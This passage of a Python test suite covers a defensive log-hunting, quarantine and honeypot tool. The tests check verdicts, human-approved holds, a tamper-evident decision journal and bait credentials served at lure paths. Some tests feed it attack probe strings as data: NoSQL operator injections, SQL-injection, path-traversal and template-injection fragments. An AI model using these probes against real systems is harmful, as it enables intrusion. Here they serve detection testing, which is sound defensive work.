        for path in ('/items?price[$gt]=5', '/api/x?filters[email][$ne]=a', '/api/x?where={"name":{"$ne":null}}', '/oauth?redirect_uri=http://127.0.0.1:8123/cb'):
            self.assertEqual(finding(row(path))['verdict'], 'clear', path)

    def test_a_feed_never_decides(self):
        self.assertIn('reported_address', signals(row(), reported=['8.8.0.0/16', 'not an address']))
        self.assertEqual(signals(row(), reported=['9.9.0.0/16']), set())
        self.assertEqual(finding(row(), reported=[A])['verdict'], 'watch')

    def test_hostile_urls_are_cheap(self):
        for u in ('union ', 'union/**/', '../', "' ", "'", '{{7', 'eyJ', 'eyJa.', '%25', '<', '[', '[a ', '"', '\\"', '" ', 'sleep(', '//', '/./', '${7*', 'artex', '-'):
            started = time.process_time()
            hunt([row('/' + u * 9000, agent=u * 9000), f'8.8.8.8 - - [20/Dec/2026:10:00:00 +0000] "GET /{u * 9000} HTTP/1.1" 200 1 "-" "{u * 9000}"', u * 30000])
            self.assertLess(time.process_time() - started, 2, u)


class Judging(unittest.TestCase):
    def test_whoever_was_tricked_is_not_held(self):
        for agent in (CHROME, 'Slackbot-LinkExpanding 1.0', 'WhatsApp/2.23', 'facebookexternalhit/1.1', ''):
            f = finding(row(BOTH, agent=agent))
            self.assertEqual((f['verdict'], f['hold']), ('hostile', False), agent)

    def test_a_developer_office_is_not_held(self):
        tools = [row('/x', t=i, agent=a) for i, a in enumerate(('curl/8', 'python-requests/2', 'Wget/1'))]
        self.assertFalse(finding(*tools, row(BOTH, t=9))['hold'])

    def test_a_shared_address_is_not_held(self):
        self.assertFalse(finding(*(row(t=i, session=f'p{i}') for i in range(6)), row(BOTH, agent='curl/8'))['hold'])

    def test_a_home_is_not_held(self):
        def page(*targets, **k):
            return [row(t, t=i, **dict(dict(sec_fetch_site='same-origin'), **k)) for i, t in enumerate(targets)]
        attack, whole = row(BOTH, t=99, agent='curl/8', status=404), ('/', '/a.css', '/b.js')
        f = finding(*page(*whole), attack)
        self.assertEqual((f['verdict'], f['hold']), ('hostile', False))
        self.assertIn('browses normally', f['needs_person'])
        plain = [f'8.8.8.8 - - [20/Dec/2026:10:00:0{i} +0000] "GET {t} HTTP/1.1" 200 1 "-" "{a}"' for i, (t, a) in enumerate([(w, CHROME) for w in whole] + [(BOTH, 'curl/8')])]
        self.assertFalse(finding(*plain)['hold'])  # a log without that header
        # none of these proves that somebody is there
        for other in (page('/'), page('/a.css', '/b.js', '/c.png'), page('/', '/a.css', '/a.css'), page(*whole, sec_fetch_site=''), page(*whole, status=404),
                      page(*whole, agent='Mozilla/5.0 (compatible; RedAmon/4.7)'), page(*whole, agent=CHROME + ' Googlebot/2.1'), page(*whole, agent='curl/8')):
            self.assertTrue(finding(*other, attack)['hold'], other)

    def test_the_reason_fits_the_visitor(self):
        script = [row(f'/x{i}', t=i, agent='python-requests/2', status=404) for i in range(30)] + [
            row('/openapi.json', t=40, agent='python-requests/2')] + [row(f'/api/{i}?q=../../../x', t=41 + i, agent='python-requests/2', status=404) for i in range(4)]
        self.assertIn('script', finding(*script)['needs_person'])
        self.assertIn('web page', finding(row(BOTH))['needs_person'])
        at_home = [row('/'), row('/a.css', t=1), row('/b.js', t=2)]
        self.assertIn('web page', finding(*at_home, row(BOTH, t=3))['needs_person'])  # perhaps the same one: nothing shows a second person
        self.assertIn('somebody', finding(*at_home, row(BOTH, t=3, agent='curl/8'))['needs_person'])

    def test_whoever_uses_the_bait_is_held(self):
        def use(t=0, **more):
            return [dict(dict(when=NOON + t, client=A, method='GET', target='/api/v1/orders', status=200, agent=CHROME, sec_fetch_site='', used='bait-1'), **more)]
        for u in (dict(via='token'), dict(via='form', sec_fetch_site='same-origin'), dict(via='form', agent='curl/8.7')):
            f = finding(row(), diary=use(**u))
            self.assertEqual((f['verdict'], f['hold'], [e['signal'] for e in f['evidence']]), ('hostile', True, ['bait_used']), u)
        tricked = finding(row(), diary=use(via='form', sec_fetch_site='cross-site'))  # a page can submit a form for its visitor
        self.assertEqual((tricked['verdict'], tricked['hold']), ('suspicious', False))
        self.assertTrue(finding(diary=use(via='token'))['hold'])  # seen only by the snare
        late = finding(row(), diary=use(5000, via='token'))
        self.assertEqual((late['requests'], late['last'][11:16]), (2, '13:23'))
        self.assertEqual(finding(row('/api/v1/orders'), diary=use(1, via='token'))['requests'], 1)  # both logs saw the same request
        self.assertEqual(finding(row(t=90000), diary=use(via='token'))['verdict'], 'clear')  # the address may have a new owner
        self.assertEqual(finding(row(), diary=[dict(use()[0], used=None, tried='bait-1')])['verdict'], 'clear')
        family = [row(p, t=i) for i, p in enumerate(('/', '/a.css', '/a.png'))]
        self.assertFalse(finding(*family, diary=use(9, via='token'))['hold'])

    def test_a_script_that_takes_the_bait_is_held(self):
        self.assertTrue(finding(row(BOTH, agent='python-requests/2'))['hold'])

    def test_rehearsal(self):
        for seed in range(20):
            self.assertEqual([who for who, _, ok in rehearse(seed) if not ok], [], seed)

    def test_measure(self):
        people = [row(f'/private{i}', client=f'8.{i // 200}.{i % 200}.9', tls='t', session=f's{i}', sec_fetch_site='none') for i in range(1500)]
        m = measure(hunt(people))
        self.assertTrue(m['ready'], m)
        self.assertNotRegex(json.dumps(m), r'private|8\.\d|Mozilla')
        self.assertFalse(measure(hunt(people[:50]))['ready'])
        self.assertFalse(measure(hunt(people + [row(BOTH, agent='curl/8')]))['ready'])
        self.assertTrue(hunt([row(client='10.0.0.5', t=i) for i in range(9)])['warnings'])


class Deciding(Folder):
    """What was decided, by which rules, why, and by whom."""
    def setUp(self):
        super().setUp()
        self.q, self.now = self.dir / 'q', time.time()
        last = datetime.fromtimestamp(self.now, timezone.utc).isoformat()
        def f(client, verdict='hostile', hold=True, why='', signal='lure_touched'):
            return dict(client=client, verdict=verdict, hold=hold, needs_person=why, requests=1, first=last, last=last, evidence=[dict(signal=signal, detail='/.env')])
        self.found = [f(A), f('1.1.1.1', hold=False, why='several people seem to share this address'), f('9.9.9.9', 'suspicious', False, 'not hostile'), f('8.8.4.4', 'watch', False, 'not hostile')]
        self.rules = dict(version='1.3.0', mark='abc', ignored=[], lures='built-in')

    def run_hold(self, *more, apply=True, rules=None):
        (self.dir / 'r.json').write_text(json.dumps(dict(findings=self.found, rules=rules or self.rules)))
        return command('hold', self.dir / 'r.json', '--folder', self.q, *more, *(['--apply'] if apply else []))

    def all(self):
        return Quarantine(self.q).decisions()

    def short(self):
        return [(d['client'], d['action'], d['why'], d['by']) for d in self.all()]

    def test_every_decision_is_kept_with_its_reason(self):
        self.assertEqual(self.run_hold()[0], 0)
        self.assertEqual(self.short(), [(A, 'held', 'lure_touched', 'automatic'), ('1.1.1.1', 'not held', 'several people seem to share this address', 'automatic'), ('9.9.9.9', 'not held', 'only suspicious', 'automatic')])
        first = self.all()[0]
        self.assertEqual((first['rules'], first['evidence'], first['verdict'], first['n']), (self.rules, [dict(signal='lure_touched', detail='/.env')], 'hostile', 1))
        self.assertTrue(first['account'])
        self.assertLess(abs(datetime.fromisoformat(first['at']).timestamp() - self.now), 60)

    def test_looking_writes_nothing(self):
        self.run_hold(apply=False)
        self.assertEqual(self.all(), [])

    def test_the_same_decision_is_written_once_and_new_rules_again(self):
        self.run_hold()
        self.run_hold()
        self.assertEqual(len(self.all()), 3)
        self.found[2]['evidence'].append(dict(signal='toolbox', detail='x'))
        self.run_hold()
        self.assertEqual(len(self.all()), 4)
        self.run_hold()
        self.assertEqual(len(self.all()), 4)
        self.run_hold(rules=dict(self.rules, mark='def'))
        self.assertEqual([d['rules']['mark'] for d in self.all()], ['abc'] * 4 + ['def'] * 2)

    def test_a_person_decides_with_a_name(self):
        for option in ('--approve', '--leave'):
            self.assertEqual(self.run_hold(option, '1.1.1.1')[0], 4)
        self.assertEqual(self.run_hold('--approve', '1.1.1.1', '--leave', '1.1.1.1', '--by', 'Ana')[0], 4)
        self.assertEqual(self.run_hold('--approve', '7.7.7.7', '--by', 'Ana')[0], 4)
        self.assertEqual(self.all(), [])
        self.assertEqual(self.run_hold('--approve', '1.1.1.1', '--approve', '9.9.9.9', '--leave', A, '--by', 'Ana', '--note', 'our own test')[0], 0)
        self.assertEqual(sorted(Quarantine(self.q).held()), ['1.1.1.1', '9.9.9.9'])
        self.assertEqual(self.short(), [('1.1.1.1', 'held', 'lure_touched', 'Ana'), ('9.9.9.9', 'held', 'lure_touched', 'Ana'), (A, 'left alone', 'decided by a person', 'Ana')])
        self.assertEqual({d['note'] for d in self.all()}, {'our own test'})
        command('release', '1.1.1.1', '--folder', self.q, '--by', 'Bia', '--note', 'customer')
        self.assertEqual((self.short()[-1], self.all()[-1]['note']), (('1.1.1.1', 'released', 'released', 'Bia'), 'customer'))

    def test_what_a_person_left_alone_is_not_contradicted_by_the_same_evidence(self):
        self.run_hold('--leave', '9.9.9.9', '--by', 'Ana')
        self.run_hold()
        self.assertEqual([x[1] for x in self.short() if x[0] == '9.9.9.9'], ['left alone'])
        self.found[2]['evidence'].append(dict(signal='toolbox', detail='x'))
        self.run_hold()
        self.assertEqual([x[1] for x in self.short() if x[0] == '9.9.9.9'], ['left alone', 'not held'])

    def test_a_person_cannot_hold_who_is_protected(self):
        self.found[1]['client'] = '10.0.0.1'
        self.run_hold('--approve', '10.0.0.1', '--approve', '9.9.9.9', '--allow', '9.9.9.0/24', '--by', 'Ana')
        self.assertEqual(list(Quarantine(self.q).held()), [A])
        self.assertEqual({c: (why, by) for c, action, why, by in self.short() if action == 'not held'}, {'10.0.0.1': ('internal address', 'Ana'), '9.9.9.9': ('allowed', 'Ana')})

    def test_approving_who_is_already_held_is_written(self):
        self.run_hold()
        self.run_hold('--approve', A, '--by', 'Ana')
        self.assertEqual(self.short()[-1], (A, 'held', 'lure_touched', 'Ana'))
        self.assertEqual(len(Quarantine(self.q).journal()), 1)

    def test_a_limit_and_the_end_of_the_time_are_written(self):
        self.assertEqual(self.run_hold('--at-once', '0')[0], 3)
        self.assertEqual(self.short()[0][:3], ('*', 'not held', 'limit passed: 1 new, 0 already held'))
        self.run_hold()
        Quarantine(self.q, clock=lambda: self.now + 90000).release()
        self.assertEqual(self.short()[-1], (A, 'released', 'expired', 'automatic'))

    def test_a_change_is_noticed(self):
        self.run_hold()
        q = Quarantine(self.q)
        whole = q.file.read_bytes()
        count, mark, wrong = q.check()
        self.assertEqual((count, mark, wrong), (3, self.all()[-1]['mark'], ''))
        for change, says in (("UPDATE decisions SET entry = replace(entry, 'several', 'some') WHERE n = 2", 'entry 2 was changed'), ("UPDATE decisions SET client = '1.2.3.4' WHERE n = 1", 'entry 1 was changed'),
                             ('DELETE FROM decisions WHERE n = 2', 'entry 2 is missing'), ('DELETE FROM decisions WHERE n = 1', 'entry 1 is missing'), ("UPDATE decisions SET mark = 'x' WHERE n = 3", 'entry 3 was changed'),
                             ("UPDATE decisions SET entry = 'x' WHERE n = 3", 'entry 3 was changed')):
            with contextlib.closing(sqlite3.connect(q.file)) as db:
                db.execute(change)
                db.commit()
            self.assertEqual(q.check()[2], says, change)
            self.assertEqual(command('decisions', '--check', '--folder', self.q)[0], 1)
            q.file.write_bytes(whole)
        with contextlib.closing(sqlite3.connect(q.file)) as db:
            db.execute('DELETE FROM decisions WHERE n = 3')
            db.commit()
        self.assertEqual(q.check()[2], '')  # the end can be cut: only a mark kept elsewhere shows it
        self.assertIn('not here', q.check(mark)[2])
        self.assertEqual(command('decisions', '--expect', mark, '--folder', self.q)[0], 1)
        q.file.write_bytes(whole)
        self.run_hold('--approve', '9.9.9.9', '--by', 'Ana')
        self.assertEqual((q.check(mark)[2], q.check(mark[:12])[2]), ('', ''))
        self.assertIn('not here', q.check(mark[:5])[2])
        self.assertEqual(command('decisions', '--expect', mark, '--folder', self.q)[0], 0)

    def test_the_command(self):
        self.assertEqual(command('decisions', '--folder', self.q)[0], 4)
        self.assertFalse(self.q.exists())
        self.found[0]['evidence'][0]['detail'] = '\x1b[2J'
        self.run_hold()
        code, out, _ = command('decisions', '--folder', self.q)
        self.assertEqual(code, 0)
        self.assertNotIn('\x1b', out)
        for x in ("HELD '8.8.8.8'", "NOT HELD '1.1.1.1'", 'several people', 'rules: 1.3.0 abc', "by: 'automatic'"):
            self.assertIn(x, out)
        self.assertEqual([d['client'] for d in json.loads(command('decisions', '--folder', self.q, '--who', A, '--json')[1])], [A])

    def test_a_database_of_an_older_version_still_works(self):
        q = Quarantine(self.q)
        with contextlib.closing(sqlite3.connect(q.file)) as db:
            db.executescript('CREATE TABLE held (client TEXT PRIMARY KEY, until REAL NOT NULL, reason TEXT NOT NULL); CREATE TABLE journal (at REAL NOT NULL, action TEXT NOT NULL, client TEXT NOT NULL, detail TEXT NOT NULL);')
            db.execute("INSERT INTO held VALUES ('1.1.1.1', ?, 'old')", (self.now + 600,))
            db.commit()
        self.assertEqual(self.run_hold(rules={})[0], 0)
        self.assertEqual(sorted(Quarantine(self.q).held()), ['1.1.1.1', A])
        self.assertIn('whole', command('decisions', '--check', '--folder', self.q)[1])

    def test_the_rules_are_in_every_report(self):
        r = hunt([row(BOTH)])['rules']
        self.assertEqual((r['version'], r['mark'], r['lures'], r['ignored']), (__version__, rules(), 'built-in', []))
        self.assertRegex(rules(), r'^[0-9a-f]{12}$')
        other = hunt([row(BOTH)], lures=['/x'], ignore=['toolbox'])['rules']
        self.assertEqual((other['lures'], other['ignored']), (['/x'], ['toolbox']))
        copy = self.dir / 'copy'
        shutil.copytree(ROOT / 'arapuca', copy)
        self.assertEqual(rules(copy), rules())
        for name in ('hunt.py', 'events.py', 'signals.py', 'signatures.json'):
            text = (copy / name).read_bytes()
            (copy / name).write_bytes(text.replace(b'\n', b'\r\n'))
            self.assertEqual(rules(copy), rules(), name)
            (copy / name).write_bytes(text + b'#')
            self.assertNotEqual(rules(copy), rules(), name)
            (copy / name).write_bytes(text)

    def test_the_study_tells_what_was_decided(self):
        log = self.dir / 'log'
        log.write_text(row(BOTH) + '\n')
        self.run_hold('--approve', A, '--by', 'Ana', '--note', 'seen by hand')
        command('release', A, '--folder', self.q)
        base = ['study', log, '--who', A]
        self.assertIn(f'Arapuca {__version__}, `{rules()}`', command(*base)[1])
        self.assertNotIn('What was decided', command(*base)[1])
        out = command(*base, '--folder', self.q)[1]
        for x in ('## What was decided', '**held**, by Ana. lure', 'seen by hand', '(rules 1.3.0, `abc`)', '**released**, by automatic'):
            self.assertIn(x, out)
        hidden = command(*base, '--folder', self.q, '--publish')[1]
        self.assertIn('by a person', hidden)
        self.assertNotRegex(hidden, 'Ana|seen by hand|8\\.8\\.8\\.8')
        self.assertIn('**isolado**, por Ana', command(*base, '--folder', self.q, '--language', 'pt')[1])
        self.assertEqual(command(*base, '--folder', self.dir / 'none')[0], 4)
        self.assertFalse((self.dir / 'none').exists())

    def test_a_single_request_reads_well(self):
        log, diary = self.dir / 'log', self.dir / 'diary'
        log.write_text(row('/.env') + '\n')
        given = json.dumps(dict(when=NOON, client=A, target='/.env', given='x-sync-12345678')) + '\n'
        diary.write_text(given)
        run = lambda *more: command('study', log, '--diary', diary, '--who', A, *more)[1]
        pt = run('--language', 'pt')
        for x in ('- Atividade: 1 pedido, 2026-01-01 12:00:00\n', 'Recebeu uma senha da isca em 2026-01-01 12:00:00, no caminho /.env.', 'Pegou uma senha falsa', 'não diz se algo deu certo'):
            self.assertIn(x, pt)
        self.assertIn('Was given a bait password at 2026-01-01 12:00:00, in /.env.', run())
        log.write_text(row('/.env') + '\n' + row('/', t=5) + '\n')
        diary.write_text(given * 2)
        pt = run('--language', 'pt')
        self.assertIn('2 pedidos em 5 s, de 2026-01-01 12:00:00 a 2026-01-01 12:00:05', pt)
        self.assertIn('2x, a primeira em', pt)

    def test_every_reason_has_portuguese(self):
        source = (ROOT / 'arapuca/quarantine.py').read_text()
        for why in re.findall(r"left\[client\] = '([^']+)'", source) + ['expired', 'released', 'allowed', 'only suspicious', 'decided by a person']:
            self.assertIn(why, WHY)


class Holding(Folder):
    def setUp(self):
        super().setUp()
        self.now = NOON
        self.q = Quarantine(self.dir / 'q', clock=lambda: self.now)

    def f(self, client=A, ago=0, **k):
        return dict(dict(client=client, verdict='hostile', hold=True, last=datetime.fromtimestamp(self.now - ago, timezone.utc).isoformat(), evidence=[dict(signal='x')]), **k)

    def hold(self, *fs, **k):
        limits = {x: k.pop(x) for x in ('at_once', 'at_most') if x in k}
        r = self.q.hold(self.q.plan(fs, **k)[0], **limits)
        self.q.export()
        return r

    def text(self, name='held.txt'):
        return (self.dir / 'q' / name).read_text()

    def test_time_runs_from_the_last_request(self):
        old = self.f(ago=1000)
        self.hold(old)
        until = self.q.held()[A]['until']
        self.now += 60
        self.hold(old)
        self.assertEqual((self.q.held()[A]['until'], until), (until, NOON - 1000 + 3600))
        self.hold(self.f(ago=-10 ** 7), minutes=10 ** 9)
        self.assertLessEqual(self.q.held()[A]['until'], self.now + 86400)
        self.now += 90000
        self.assertEqual(self.q.held(), {})
        self.assertEqual(self.q.release(), {A: 'expired'})

    def test_doubt_means_no(self):
        for f in (self.f(ago=7200), self.f(hold=False), self.f(hold='yes'), self.f(last=None), self.f(last='x'), self.f(verdict='suspicious'), self.f(client='10.0.0.1'), self.f(client='x; }'), {}):
            self.assertEqual(self.hold(f), [], f)
        self.assertEqual(self.hold(self.f(), allow=['8.8.8.0/24']), [])

    def test_limits_add_nobody(self):
        self.hold(self.f())
        self.assertIsNone(self.hold(*(self.f(f'8.8.4.{i}') for i in range(60))))
        self.assertIsNone(self.hold(self.f('1.1.1.1'), at_most=1))
        self.assertEqual(list(self.q.held()), [A])

    def test_release_and_journal(self):
        self.hold(self.f(), self.f('1.1.1.1'), self.f('9.9.9.9'))
        self.assertEqual(self.q.release([A], allow=['1.1.1.0/24']), {A: 'released', '1.1.1.1': 'allowed'})
        self.q.release(everyone=True)
        self.q.export()
        self.assertEqual(self.text(), '')
        self.assertEqual([j['action'] for j in self.q.journal()], ['hold'] * 3 + ['release'] * 3)

    def test_lists_change_only_when_needed(self):
        self.hold(self.f(), self.f('2001:4860:4860::8888'))
        self.assertEqual(self.text('held.map'), '2001:4860:4860::8888 1;\n8.8.8.8 1;\n')
        self.assertEqual(json.loads(self.text('held.aws-ipv4.json')), ['8.8.8.8/32'])
        self.assertTrue(self.text('held.nft').startswith('table inet arapuca\ndelete table inet arapuca\n'))
        self.assertEqual(self.q.export(), [])
        self.now += 1
        self.assertEqual(self.q.export(), ['held.nft'])

    def test_a_damaged_database_changes_nothing(self):
        report = self.dir / 'r.json'
        self.now = time.time()
        report.write_text(json.dumps(dict(findings=[self.f()])))
        self.assertEqual(command('hold', report, '--folder', self.dir / 'q', '--apply')[0], 0)
        self.q.file.write_bytes(b'this is not a database' * 100)
        for c in (['hold', report, '--apply'], ['release']):
            self.assertEqual(command(*c, '--folder', self.dir / 'q')[0], 4)
            self.assertEqual(self.text(), A + '\n')

    def test_nothing_happens_without_apply(self):
        report = self.dir / 'r.json'
        self.now = time.time()
        report.write_text(json.dumps(dict(findings=[self.f()])))
        self.assertIn('Nothing was changed', command('hold', report, '--folder', self.dir / 'q')[1])
        self.assertEqual(self.q.held(), {})


class Baiting(Folder):
    def setUp(self):
        super().setUp()
        self.now = NOON
        self.diary = snare.Diary(self.dir / 'd')
        self.scene = snare.Scene(b'key', clock=lambda: self.now)
        self.snare = snare.Snare(self.scene, self.diary, ['127.0.0.1/32'], delay=(0, 0))

    def ask(self, *requests, trap=None):
        """Each request: (method, target, {headers}, body). Returns [(status, headers, body)]."""
        async def go():
            server = await (trap or self.snare).serve(port=0)
            out = []
            try:
                for method, target, headers, body in requests:
                    r, w = await asyncio.open_connection(*server.sockets[0].getsockname()[:2])
                    h = [('Host', 'x'), ('X-Forwarded-For', A), ('Connection', 'close'), ('Content-Length', len(body))]
                    pairs = headers if isinstance(headers, list) else [x for x in h if x[0] not in headers] + list(headers.items())
                    w.write(f'{method} {target} HTTP/1.1\r\n'.encode() + b''.join(f'{k}: {v}\r\n'.encode() for k, v in pairs) + b'\r\n' + body)
                    data = await asyncio.wait_for(r.read(), 5)
                    w.close()
                    head, _, text = data.partition(b'\r\n\r\n')
                    first, *rest = head.decode('latin-1').split('\r\n')
                    out.append((int(first.split(' ')[1]) if first else 0, dict(x.split(': ', 1) for x in rest), text.decode()))
            finally:
                server.close()
            return out
        return asyncio.run(go())

    def get(self, target, **headers):
        return self.ask(('GET', target, {k.replace('_', '-'): v for k, v in headers.items()}, b''))[0]

    def last(self):
        return list(self.diary.read())[-1]

    def test_the_trail(self):
        status, _, text = self.get('/backup/')
        self.assertEqual(status, 403)
        copy = json.loads(self.get(re.search(r'(/backup/\w+/settings\.json)', text)[1])[2])
        env, n = dict(x.split('=', 1) for x in self.get('//.env')[2].split()), self.scene.names
        self.assertEqual((env[n['password']], env[n['token']]), (copy['password'], copy['api']['token']))
        self.assertEqual(self.get('/api/v1/orders')[0], 401)
        self.assertEqual(self.get('/api/v1/orders', Authorization='Bearer ' + copy['api']['token'], X_Forwarded_For='9.9.9.9')[0], 200)
        self.assertEqual((self.last()['client'], self.last()['used']), ('9.9.9.9', copy['service']))
        body = f'username={copy["service"]}&password={copy["password"]}'.encode()
        status, headers, _ = self.ask(('POST', '/login', {}, body))[0]
        self.assertEqual((status, headers['Location']), (302, '/home'))
        self.assertEqual(self.get('/home', Cookie=headers['Set-Cookie'].split(';')[0])[0], 200)
        self.assertEqual(self.get('/home')[0], 302)
        who = snare.trace(self.diary, copy['service'])
        self.assertEqual((who[A]['given'], who['9.9.9.9']['used']), (2, 1))

    def test_from_the_snare_to_the_hunt(self):
        token, log, key = self.scene.secret(A)['token'], self.dir / 'log', self.scene.secret('1.2.3.4')
        log.write_text(row(client='9.9.9.9') + '\n')
        self.get('/api/v1/orders', X_Api_Key=token)
        self.ask(('POST', '/login', {'X-Forwarded-For': '1.2.3.4', 'User-Agent': CHROME, 'Sec-Fetch-Site': 'cross-site'}, f'user={key["account"]}&password={key["password"]}'.encode()))
        self.assertEqual([e['via'] for e in self.diary.read()], ['token', 'form'])
        code, out, _ = command('hunt', log, '--diary', self.dir / 'd', '--json')
        self.assertEqual((code, {f['client']: f['hold'] for f in json.loads(out)['findings']}), (1, {A: True, '1.2.3.4': False}))
        self.assertIn('bait_used', command('hunt', log, '--diary', self.dir / 'd')[1])
        self.assertEqual(command('hunt', log, '--diary', self.dir / 'wrong name')[0], 4)

    def test_neighbours_see_no_difference_and_nothing_is_public(self):
        for p in ('/.env', '/.git/config', '/backup', '/login', self.scene.bundle + '.map'):
            self.assertEqual(self.get(p)[2], self.get(p, X_Forwarded_For='8.8.8.200')[2], p)
        self.assertEqual(self.get('/.env', X_Forwarded_For='2a00:1:2:3::1')[2], self.get('/.env', X_Forwarded_For='2a00:1:2:3:9::9')[2])
        self.assertNotEqual(snare.Scene(b'other').secret(A), self.scene.secret(A))
        self.assertGreater(len({snare.Scene(str(i).encode()).company for i in range(30)}), 20)

    def test_old_bait_is_still_recognised(self):
        old = self.scene.secret(A)
        self.now += 5 * snare.WEEK
        self.assertNotEqual(self.scene.secret(A), old)
        self.now += 95 * snare.WEEK
        self.assertEqual(self.scene.recognise(token=old['token']), old['account'])  # there is no list that could forget

    def test_bait_of_older_versions_is_still_recognised(self):
        old = self.scene.shared(self.scene.week())
        self.assertEqual(self.scene.recognise(old['account'], old['password']), old['account'])
        for weeks, known in ((11, True), (1, False)):
            self.now += weeks * snare.WEEK
            self.assertEqual((self.scene.recognise(old['account'], old['password']), self.scene.recognise(token=old['token'])), (old['account'] if known else '',) * 2)
            self.assertEqual(self.scene.carried('/?x=' + old['password'], {}, b''), (old['account'], 'form') if known else ('', ''))
            self.assertEqual(self.scene.carried('/', {}, b'x=' + old['token'].encode()), (old['account'], 'form') if known else ('', ''))
            self.assertEqual(self.scene.is_bait_account(old['account']), known)

    def test_no_phrase_is_the_same_in_every_snare(self):
        """One constant sentence in this public source would be enough to recognise every snare."""
        common = r'''<!DOCTYPE html>|<html lang="en">|<meta charset="utf-8">|<input (?:name="username" autocomplete="username"|type="password" name="password")>|<form action="/login" method="post">|</?\w+>|<p class="error">|<a href="/api/openapi\.json">|\[core\]|\[default\]|\[remote "origin"\]''' \
                 r'''|\s*(?:repositoryformatversion = 0|bare = false)|(?:ref: )?refs/heads/main|User-agent: \*|Disallow: /\S+|\w+=(?:/api/v1|/api/openapi\.json)'''  # real servers and tools write these too
        paths = [*DEFAULT_LURES, '/login', '/api/v1/orders', '/nothing', '/robots.txt', '/backup']
        said = defaultdict(list)
        for k in range(40):
            s = snare.Snare(snare.Scene(bytes([k]) * 32), self.diary)
            for path in paths:
                said[path].append(s.answer('GET', tidy(path), {}, b'', A)[2] and s.answer('GET', tidy(path), {}, b'', A)[1])
            said['wrong'].append(s.answer('POST', '/login', {}, b'username=a&password=b', A)[1])
            ticket = s.scene.secret(A)['token']
            said['home'].append(s.answer('GET', '/home', {'x-api-key': ticket}, b'', A)[1])
        for path, texts in said.items():
            self.assertGreater(len(set(texts)), 7 if path != '/.git/HEAD' else 0, path)
            pieces = [set(re.split(r'\n|(?<=>)|(?=<)|(?<=[.:,]) ', t)) for t in texts]
            left = [p for p in set.intersection(*pieces) if len(p) > 11 and not re.fullmatch(common, p)]
            self.assertEqual(left, [], path)
        self.assertGreater(len({tuple(snare.Scene(bytes([k]) * 32).names.values()) for k in range(40)}), 35)
        self.assertGreater(len({tuple(snare.Scene(bytes([k]) * 32).routes) for k in range(40)}), 25)

    def test_the_settings_file_is_believable(self):
        for k in range(60):
            s = snare.Scene(bytes([k]) * 32)
            now, old = s.settings(s.secret(A), '/.env'), s.settings(s.secret(A), '/.env.old')
            lines = now.splitlines()
            self.assertEqual(len({x.partition('=')[0] for x in lines}), len(lines), k)  # no name twice
            for value in (*s.secret(A).values(), '/api/v1', '/api/openapi.json', s.build):
                self.assertEqual(sum(x.endswith('=' + value) for x in lines), 1, value)
            self.assertEqual(s.names['account'].split('_')[0], s.names['password'].split('_')[0])  # they are called alike
            self.assertEqual(now == old, s.build.split('.')[1] == '0')
            self.assertEqual((now, len(s.routes), 'orders' in s.routes), (snare.Scene(bytes([k]) * 32).settings(s.secret(A), '/.env'), 3, True))

    def test_which_bait_works(self):
        entry = lambda client, t, **k: dict(when=NOON + t, client=client, target='/', **k)
        d = [entry('1.1.1.1', 0, bait='.env', given='a'), entry('1.1.1.9', 5, bait='.env', given='a'), entry('1.1.1.1', 10, bait='.git/config', given='a'), entry('2.2.2.2', 0, bait='.env', given='b'), entry('2.2.2.2', 0, bait='.git/head'),
             entry('9.9.9.9', 70, used='a'), entry('8.8.8.8', 99, used='a'), entry('3.3.3.3', 1, bait='.env', given='old'), entry('4.4.4.4', 1, bait='.env', given='old'), entry('5.5.5.5', 50, used='old'), entry('5.5.5.5', 50, used='never'), dict(when='x'), dict(client='1.1.1.1')]
        for diary in (d, d[::-1]):
            r = score(diary)
            self.assertEqual([tuple(b.values()) for b in r['baits']], [('/.git/config', 1, 1, 1, 60.0), ('/.env', 5, 4, 0, None), ('/.git/head', 1, 1, 0, None)])
            self.assertEqual(r['unknown'], 2)
        self.get('/.env')
        code, out, _ = command('score', '--diary', self.dir / 'd')
        self.assertEqual((code, '/.env' in out), (0, True))
        self.assertEqual(json.loads(command('score', '--json', '--diary', self.dir / 'd')[1])['baits'][0]['answered'], 1)
        self.assertEqual(command('score', '--diary', self.dir / 'none')[0], 4)

    def test_every_secret_tells_who_took_it(self):
        people = [f'8.{i}.{j}.1' for i in range(4) for j in range(50)]
        made = [self.scene.secret(p) for p in people]
        for kind in ('account', 'password', 'token'):
            self.assertEqual(len({m[kind] for m in made}), 200, kind)
        for m in made[:20]:
            self.assertEqual((self.scene.recognise(m['account'], m['password']), self.scene.recognise(token=m['token'])), (m['account'],) * 2)
            mark = m['account'][-8:]  # nothing in the three may look related
            self.assertFalse(mark in m['password'] or mark in m['token'] or m['password'][:8] in m['token'])
            self.assertEqual(self.scene.carried('/', {}, f'abc{m["password"]}'.encode()), (m['account'], 'form'))
            self.assertEqual(self.scene.carried('/?q=' + ''.join(f'%{ord(c):02x}' for c in m['password']), {}, b''), (m['account'], 'form'))
        a, b = made[:2]
        self.assertEqual(self.scene.recognise(a['account'], b['password']), '')
        for wrong in (a['password'][:-1] + ('0' if a['password'][-1] != '0' else '1'), a['password'][1:], 'f' * 20, '', 'x' * 20):
            self.assertEqual(self.scene.recognise(a['account'], wrong), '', wrong)
        self.assertEqual(snare.Scene(b'other').recognise(token=a['token']), '')
        self.assertEqual((self.scene.is_bait_account(a['account']), self.scene.is_bait_account('admin'), self.scene.is_bait_account(a['account'] + '0')), (True, False, False))

    def test_the_password_that_travels(self):
        env, n = dict(x.split('=', 1) for x in self.get('/.env')[2].split()), self.scene.names
        self.assertEqual((env[n['base']], self.get(env[n['docs']])[0], self.get(env[n['base']] + '/status')[0]), ('/api/v1', 200, 200))  # the clue leads somewhere
        self.get(env[n['base']] + '/orders', Authorization='Bearer ' + env[n['token']], X_Forwarded_For='9.9.9.9')
        for source in (list(self.diary.read()), self.diary.read()):
            r = hunt([row(client='1.1.1.1')], diary=source)
            self.assertEqual([(c['addresses'], c['reasons']) for c in r['campaigns']], [([A, '9.9.9.9'], ['a bait password given to one address was used by another'])])
            self.assertEqual([(f['client'], f['hold']) for f in r['findings'] if f['verdict'] == 'hostile'], [('9.9.9.9', True)])  # the other one only took it
        self.get('/.env', X_Forwarded_For='7.7.7.7')
        both = [dict(e, used='same') if 'used' in e else dict(e, given='same') if 'given' in e else e for e in self.diary.read()]
        self.assertEqual(hunt([row(client='1.1.1.1')], diary=both)['campaigns'], [])  # bait that everybody was given points at nobody

    def test_no_submitted_value_is_ever_written(self):
